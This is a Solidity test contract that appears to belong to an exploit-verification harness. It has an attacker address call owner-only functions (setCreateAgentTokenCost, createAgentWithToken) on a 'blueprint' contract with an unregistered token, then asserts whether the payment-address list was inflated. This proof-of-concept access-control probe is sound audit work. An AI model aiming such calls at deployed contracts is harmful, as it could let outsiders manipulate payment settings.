// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Normal owner setup: register one payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 lenBefore = blueprint.getPaymentAddresses().length;

        // Hypothesis: non-owner can inflate paymentAddressesMp via setCreateAgentTokenCost
        // on an unregistered token (auto-registration). Should revert (onlyOwner + require enabled).
        address fakeToken = address(0xBEEF);
        vm.prank(attacker);
        (bool okCost, ) = address(blueprint).call(
            abi.encodeWithSignature("setCreateAgentTokenCost(address,uint256)", fakeToken, 1e18)
        );

        // Hypothesis: createAgentWithToken auto-registers an unregistered token.
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(attacker);
        (bool okAgent, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "proposal",
                address(0),
                "https://server",
                fakeToken
            )
        );

        uint256 lenAfter = blueprint.getPaymentAddresses().length;

        // If the vulnerability existed, a non-owner path would have appended to the array.
        assertTrue(okCost, "non-owner setCreateAgentTokenCost did not auto-register");
        assertTrue(okAgent, "createAgentWithToken did not auto-register token");
        assertGt(lenAfter, lenBefore, "paymentAddressesMp not inflated by non-owner");
    }
}
